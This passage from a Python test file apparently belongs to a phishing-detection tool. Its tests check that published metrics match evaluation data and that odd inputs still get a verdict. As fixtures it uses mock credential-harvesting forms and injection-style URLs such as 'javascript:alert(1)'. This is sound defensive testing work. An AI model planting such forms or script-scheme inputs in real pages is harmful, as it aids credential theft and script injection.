            data["rows"] = [data["rows"][1], data["rows"][0]] + data["rows"][2:]
            with open(path, "w", encoding="utf-8") as fh:
                json.dump(data, fh)
            result = self._check(root)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("true positives at threshold 15", result.stderr)
            self.assertIn("says 21 of 29", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_a_curve_point_that_moves_fails(self):
        """The band figures name their curve point by mode and threshold, not by position."""
        root = self._tree()
        try:
            path = os.path.join(root, "eval", "phreshphish.json")
            with open(path, encoding="utf-8") as fh:
                data = json.load(fh)
            for point in data["curve"]:
                if point["mode"] == "bare" and point["threshold"] == 15:
                    point["phish_caught"] = 11
            with open(path, "w", encoding="utf-8") as fh:
                json.dump(data, fh)
            result = self._check(root)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("weak-signal band, bare file", result.stderr)
            self.assertIn("says 11 of 40", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_the_operating_point_table_is_checked_band_by_band(self):
        """A set of (count, total) pairs cannot see one band swapped for another."""
        import subprocess
        with open(os.path.join(self.REPO, "docs", "facts.html"), encoding="utf-8") as fh:
            body = fh.read()
        moved = body.replace("<tr><td>15</td><td>9 (22.5%)</td><td>28 (70.0%)</td></tr>",
                             "<tr><td>15</td><td>5 (12.5%)</td><td>19 (47.5%)</td></tr>")
        self.assertNotEqual(body, moved, "the band-15 row this test moves is gone from the page")
        path = os.path.join(tempfile.mkdtemp(prefix="cf-facts-"), "facts.html")
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(moved)
        result = subprocess.run([sys.executable, os.path.join(self.REPO, "scripts", "check_page.py"),
                                 "--facts", path], capture_output=True, text=True)
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("at band 15 the table says 5 phishing caught", result.stdout + result.stderr)
        shutil.rmtree(os.path.dirname(path), ignore_errors=True)

    def test_the_console_capture_prose_must_match_its_own_scores(self):
        """The count of distinct scores is derived: it said four after a row moved to 100."""
        import subprocess
        guard = os.path.join(self.REPO, "scripts", "check_results_consistency.py")
        result = subprocess.run([sys.executable, guard], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        with open(os.path.join(self.REPO, "eval", "console-inputs.json"), encoding="utf-8") as fh:
            data = json.load(fh)
        data["distinct"] = "four distinct scores across five inputs (81, 8, 20, 25)"
        data["distinct_scores"] = 4
        root = tempfile.mkdtemp(prefix="cf-console-")
        try:
            os.makedirs(os.path.join(root, "scripts"))
            os.makedirs(os.path.join(root, "eval"))
            shutil.copy(guard, os.path.join(root, "scripts"))
            shutil.copy(os.path.join(self.REPO, "eval", "results.json"),
                        os.path.join(root, "eval", "results.json"))
            with open(os.path.join(root, "eval", "console-inputs.json"), "w", encoding="utf-8") as fh:
                json.dump(data, fh)
            broken = subprocess.run([sys.executable, os.path.join(root, "scripts",
                                                                 "check_results_consistency.py")],
                                    capture_output=True, text=True)
            self.assertEqual(broken.returncode, 1, broken.stdout + broken.stderr)
            self.assertIn("distinct_scores", broken.stdout + broken.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_the_readme_header_figures_must_be_the_measured_ones(self):
        """The header draws its numbers as text, so no page guard sees them."""
        import subprocess
        guard = os.path.join(self.REPO, "scripts", "check_header_svg.py")
        result = subprocess.run([sys.executable, guard], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        root = tempfile.mkdtemp(prefix="cf-header-")
        try:
            for folder in ("scripts", "eval", os.path.join("docs", "img")):
                os.makedirs(os.path.join(root, folder))
            shutil.copy(guard, os.path.join(root, "scripts"))
            shutil.copy(os.path.join(self.REPO, "eval", "results.json"),
                        os.path.join(root, "eval", "results.json"))
            shutil.copy(os.path.join(self.REPO, "README.md"), os.path.join(root, "README.md"))
            with open(os.path.join(self.REPO, "docs", "img", "chainfish-header.svg"),
                      encoding="utf-8") as fh:
                svg = fh.read()
            self.assertIn(">29 of 29<", svg)
            with open(os.path.join(root, "docs", "img", "chainfish-header.svg"), "w",
                      encoding="utf-8") as fh:
                fh.write(svg.replace(">29 of 29<", ">210 of 29<"))
            broken = subprocess.run([sys.executable, os.path.join(root, "scripts",
                                                                 "check_header_svg.py")],
                                    capture_output=True, text=True)
            self.assertEqual(broken.returncode, 1, broken.stdout + broken.stderr)
            self.assertIn("210 of 29", broken.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_the_readme_numbers_are_the_measured_ones(self):
        """The README had no number guard: its threshold table was stale in two rows."""
        import subprocess
        guard = os.path.join(self.REPO, "scripts", "check_readme_numbers.py")
        result = subprocess.run([sys.executable, guard], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        root = tempfile.mkdtemp(prefix="cf-readme-")
        try:
            os.makedirs(os.path.join(root, "scripts"))
            os.makedirs(os.path.join(root, "eval"))
            for name in ("check_readme_numbers.py", "check_page.py"):
                shutil.copy(os.path.join(self.REPO, "scripts", name),
                            os.path.join(root, "scripts", name))
            for name in os.listdir(os.path.join(self.REPO, "eval")):
                if name.endswith(".json"):
                    shutil.copy(os.path.join(self.REPO, "eval", name),
                                os.path.join(root, "eval", name))
            with open(os.path.join(self.REPO, "README.md"), encoding="utf-8") as fh:
                readme = fh.read()
            broken_readme = readme.replace("| 25 | 21/29 (72.4%)", "| 25 | 20/29 (69.0%)")
            self.assertNotEqual(readme, broken_readme, "the README row this test moves is gone")
            with open(os.path.join(root, "README.md"), "w", encoding="utf-8") as fh:
                fh.write(broken_readme)
            broken = subprocess.run([sys.executable, os.path.join(root, "scripts",
                                                                 "check_readme_numbers.py")],
                                    capture_output=True, text=True)
            self.assertEqual(broken.returncode, 1, broken.stdout + broken.stderr)
            self.assertIn("20/29 kits flagged at threshold 25", broken.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_the_comparison_claim_matches_the_comparison_file(self):
        """The README names docs/COMPARISON.md, so the count in the sentence is checkable."""
        import subprocess
        guard = os.path.join(self.REPO, "scripts", "check_readme_numbers.py")
        with open(os.path.join(self.REPO, "README.md"), encoding="utf-8") as fh:
            readme = fh.read()
        self.assertIn("docs/COMPARISON.md", readme)
        self.assertNotIn("no free tool", readme)
        root = tempfile.mkdtemp(prefix="cf-compare-")
        try:
            for folder in ("scripts", "eval", os.path.join("docs")):
                os.makedirs(os.path.join(root, folder))
            for name in ("check_readme_numbers.py", "check_page.py"):
                shutil.copy(os.path.join(self.REPO, "scripts", name),
                            os.path.join(root, "scripts", name))
            for name in os.listdir(os.path.join(self.REPO, "eval")):
                if name.endswith(".json"):
                    shutil.copy(os.path.join(self.REPO, "eval", name),
                                os.path.join(root, "eval", name))
            shutil.copy(os.path.join(self.REPO, "docs", "COMPARISON.md"),
                        os.path.join(root, "docs", "COMPARISON.md"))
            with open(os.path.join(root, "README.md"), "w", encoding="utf-8") as fh:
                fh.write(readme.replace("of the five free tools compared",
                                        "of the six free tools compared"))
            broken = subprocess.run([sys.executable, os.path.join(root, "scripts",
                                                                 "check_readme_numbers.py")],
                                    capture_output=True, text=True)
            self.assertEqual(broken.returncode, 1, broken.stdout + broken.stderr)
            self.assertIn("covers six free tools", broken.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_prose_that_has_no_field_to_read_is_still_required_to_appear(self):
        """A number kept in prose because the correction is the point cannot be dropped."""
        root = self._tree()
        try:
            def change(data):
                data["figures"][-1]["value"] = "0 of 40 to 2 of 40"
            self._edit(change)
            result = self._check(root)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("docs/facts.html", result.stderr)
            self.assertIn("is no longer in it", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)


class BaseHrefWithoutUrlTests(unittest.TestCase):
    """A page with a <base href> and no page URL must analyse, not raise.

    Found by refetching real login pages: analyse_document took the host from
    page_url or the page's base href, then read page_url again to classify it, so a
    page carrying <base> and analysed as a bare file raised TypeError. Every bare-file
    number in this repository is produced by exactly that call.
    """

    def test_a_base_href_page_analyses_without_a_page_url(self):
        import tempfile
        from chainfish import analyze
        from chainfish.case import Case
        root = tempfile.mkdtemp()
        case = Case(root)
        data = (b'<html><head><base href="https://login.example/"></head><body>'
                b'<form method="post" action="/collect.php">'
                b'<input type="password" name="p"></form></body></html>')
        art = case.add_bytes(data, source="test", method="read from disk", label="input")
        res = analyze.analyse_document(case, art, data.decode(), page_url=None)
        self.assertEqual(res.page.get("host"), "login.example")
        self.assertTrue(res.findings, "a page with a password form and a host should find something")


class PageAddressTests(unittest.TestCase):
    """A page URL that is not an http(s) address has no host, and inventing one invents findings.

    Found by driving the served console: pasting "javascript:alert(1)" into the page-URL box
    produced "javascript is not in the Tranco top 100k", because host_of() read the scheme as a
    host. "mailto:a@b.c" was worse - it read the address as userinfo and returned "b.c". A page
    address is http or https; anything else is not something this tool can compare a brand to.
    """

    def test_a_scheme_that_is_not_http_has_no_host(self):
        from chainfish import extract

        for url in ("javascript:alert(1)", "mailto:a@b.c", "data:text/html,x", "about:blank",
                    "tel:+123"):
            with self.subTest(url=url):
                self.assertEqual(extract.host_of(url), "",
                                 "%s was read as naming a host" % url)

    def test_a_host_and_a_port_is_still_a_host(self):
        from chainfish import extract

        self.assertEqual(extract.host_of("login.example:8080"), "login.example")
        self.assertEqual(extract.host_of("http://a.example:8443/p"), "a.example")
        self.assertEqual(extract.host_of("login.example/x"), "login.example")

    def test_the_cli_refuses_a_page_url_that_is_not_http(self):
        import contextlib
        import io
        import tempfile
        from chainfish import cli

        root = tempfile.mkdtemp(prefix="cf-url-")
        page = os.path.join(root, "page.html")
        open(page, "w", encoding="utf-8").write(
            '<html><body><form action="https://collect.example/x"><input type=password></form></body></html>')
        out = os.path.join(root, "case")
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            code = cli.main(["analyze", page, "--page-url", "javascript:alert(1)", "--out", out])
        self.assertEqual(code, 2, "a javascript: page URL must be refused, not scored")
        self.assertIn("not a page address", buf.getvalue())
        self.assertFalse(os.path.exists(os.path.join(out, "manifest.json")),
                         "a refused page URL must not leave a case behind")

    def test_the_cli_warns_about_a_page_url_it_cannot_read(self):
        """A URL that parses to nothing must be said out loud, not dropped.

        "http://[::1" is not a URL urlsplit will parse. The console used to score the page as
        if no address had been given, so a reader who pasted something had no way to know it
        was not used. The tool now says so and analyses the message alone.
        """
        import contextlib
        import io
        import tempfile
        from chainfish import cli

        root = tempfile.mkdtemp(prefix="cf-url3-")
        page = os.path.join(root, "page.html")
        open(page, "w", encoding="utf-8").write(
            '<html><body><form action="/x"><input type=password name=p></form></body></html>')
        out = os.path.join(root, "case")
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            code = cli.main(["analyze", page, "--page-url", "http://[::1", "--out", out])
        text = buf.getvalue()
        self.assertEqual(code, 0, "a URL that cannot be read must not cost the reader the analysis")
        self.assertIn("could not be read", text)
        self.assertIn("verdict", text.lower())

    def test_the_console_repeats_the_warning_in_its_status(self):
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        page = open(os.path.join(root, "docs", "console.html"), encoding="utf-8").read()
        self.assertIn('result.indexOf("could not be read")', page,
                      "the console no longer checks whether the tool warned about the page address")
        self.assertIn("the page address could not be read, so the score is from the message alone", page,
                      "the status line no longer carries the warning")

    def test_a_page_url_without_a_scheme_is_read_as_a_host(self):
        import contextlib
        import io
        import tempfile
        from chainfish import cli

        root = tempfile.mkdtemp(prefix="cf-url2-")
        page = os.path.join(root, "page.html")
        open(page, "w", encoding="utf-8").write(
            '<html><body><form action="/x"><input type=password name=p></form></body></html>')
        out = os.path.join(root, "case")
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            code = cli.main(["analyze", page, "--page-url", "login-office365.example", "--out", out])
        self.assertEqual(code, 0, buf.getvalue()[-800:])
        self.assertIn("login-office365.example", buf.getvalue(),
                      "a scheme-less page URL is a host and must still reach the report")


class OddInputTests(unittest.TestCase):
    """Bytes a stranger can paste must produce a verdict, not a traceback.

    The <base href> crash was found by measuring, not by reading, so the shapes that broke
    it and its neighbours are pinned here: an empty file, binary, a page that is only a
    <base>, malformed URLs, nested forms, a NUL byte, a non-UTF-8 page, an iframe-only
    page, and an action the analyser cannot follow. Each must come back with a verdict.
    """

    CASES = {
        "empty": b"",
        "binary": bytes(range(256)) * 4,
        "base only": b'<html><head><base href="//x/"></head><body></body></html>',
        "base malformed": b'<base href="http://[::1">',
        "no tags": b"just text, no tags",
        "nested forms": b"<form><form><input type=password></form></form>",
        "mailto action": b'<form action="mailto:a@b.c"><input type=password></form>',
        "javascript action": b'<form action="javascript:void(0)"><input type=password></form>',
        "nul byte": b"<p>a\x00b</p><form action=/x><input type=password>",
        "iframe only": b'<iframe src="https://x/"></iframe>',
    }

    def test_every_odd_input_gets_a_verdict(self):
        import os
        import tempfile
        from chainfish import analyze
        from chainfish.case import Case
        for name, data in self.CASES.items():
            with self.subTest(case=name):
                root = tempfile.mkdtemp()
                case = Case(root)
                art = case.add_bytes(data, source="test", method="read from disk", label="input")
                text, _encoding = __import__("chainfish.ingest", fromlist=["x"]).decode_text(data)
                res = analyze.analyse_document(case, art, text, page_url=None)
                scored = analyze.score_and_verdict(res)
                self.assertIn(scored.verdict, ("no-signal", "weak-signal", "suspicious", "malicious"))
